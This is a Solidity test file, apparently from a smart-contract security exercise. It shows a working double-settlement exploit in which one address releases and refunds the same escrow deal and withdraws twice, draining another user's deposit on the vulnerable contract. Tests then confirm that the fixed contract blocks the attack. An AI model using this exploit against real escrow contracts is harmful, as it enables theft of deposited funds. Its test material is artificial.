// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {Escrow} from "../src/Escrow.sol";
import {EscrowFixed} from "../src/EscrowFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IE { function open(address, uint256) external payable returns (uint256); function release(uint256) external; function refund(uint256) external; function withdraw() external; }
contract Level_T2_03_Test {
    address thief = address(0xBAD); address alt = address(0xBAD2); address alice = address(0xA11CE); address shop = address(0x5409);
    function _deploy(bool f) internal returns (IE e) { vm.warp(1 days); e = f ? IE(address(new EscrowFixed())) : IE(address(new Escrow())); vm.deal(alice, 5 ether); vm.prank(alice); e.open{value: 5 ether}(shop, 30 days); }
    function exploitExt(IE e) external { vm.deal(thief, 5 ether); vm.prank(thief); uint256 id = e.open{value: 5 ether}(alt, 1 days); vm.prank(thief); e.release(id); vm.warp(3 days); vm.prank(thief); e.refund(id); vm.prank(thief); e.withdraw(); vm.prank(alt); e.withdraw(); }
    function test_exploitWorksOnVulnerable() public { IE e = _deploy(false); this.exploitExt(e); require(thief.balance + alt.balance == 10 ether && address(e).balance == 0, "paid twice, alice's deal is empty"); }
    function test_exploitFailsOnFixed() public { IE e = _deploy(true); bool ok; try this.exploitExt(e) { ok = true; } catch {} require(!ok && address(e).balance == 5 ether, "a deal settles only once"); }
    function _normal(IE e) internal { vm.prank(alice); e.release(0); vm.prank(shop); e.withdraw(); require(shop.balance == 5 ether, "seller paid"); address bob = address(0xB0B); vm.deal(bob, 1 ether); vm.prank(bob); uint256 id = e.open{value: 1 ether}(shop, 1 days); vm.warp(5 days); vm.prank(bob); e.refund(id); vm.prank(bob); e.withdraw(); require(bob.balance == 1 ether, "refunded"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
